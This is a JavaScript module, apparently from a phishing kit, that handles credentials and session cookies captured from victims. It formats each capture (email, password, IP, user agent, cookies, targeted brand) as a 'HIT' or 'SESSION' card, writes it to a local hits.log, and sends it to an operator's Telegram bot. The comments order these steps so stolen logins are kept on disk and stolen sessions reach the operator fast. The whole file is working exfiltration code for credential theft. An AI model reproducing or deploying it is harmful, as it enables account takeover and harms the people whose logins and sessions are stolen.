const fs = require('fs');
const path = require('path');
let cfg;
try {
  cfg = require('../config.json');
} catch (_) {
  cfg = require('../config.example.json');
}

const LOG = path.join(__dirname, '..', 'logs', 'hits.log');
const TELEGRAM_TIMEOUT_MS = 1200;

function card(h) {
  const lines = [];
  const session = Array.isArray(h.cookies);
  lines.push(`${session ? 'SESSION' : 'HIT'} ${h.brand || ''}`);
  lines.push(`id: ${h.sid}`);
  if (h.email) lines.push(`user: ${h.email}`);
  if (h.password) lines.push(`pass: ${h.password}`);
  if (h.ip) lines.push(`ip: ${h.ip}`);
  if (h.ua) lines.push(`ua: ${h.ua.slice(0, 240)}`);
  if (h.note) lines.push(`note: ${h.note}`);
  if (session) lines.push(`cookies: ${h.cookies.join('; ').slice(0, 3000)}`);
  lines.push(new Date().toISOString());
  return lines.join('\n');
}

function writeDisk(text) {
  try {
    fs.mkdirSync(path.dirname(LOG), { recursive: true });
    fs.appendFileSync(LOG, `${text}\n---\n`);
  } catch (err) {
    console.error(`Could not write hits.log: ${err.message}`);
  }
}

async function sendTelegram(text, site) {
  if (!site.telegramToken || !site.chatId) return;
  try {
    await fetch(`https://api.telegram.org/bot${site.telegramToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: site.chatId, text }),
      signal: AbortSignal.timeout(TELEGRAM_TIMEOUT_MS)
    });
  } catch (_) {
    // Disk logging and the login response do not depend on Telegram.
  }
}

async function notify(h, site = cfg) {
  const text = card(h);
  const session = Array.isArray(h.cookies);

  // Credentials are durable before any external call; session delivery prioritizes Telegram.
  if (!session) writeDisk(text);
  await sendTelegram(text, site);
  if (session) writeDisk(text);
}

module.exports = { notify };
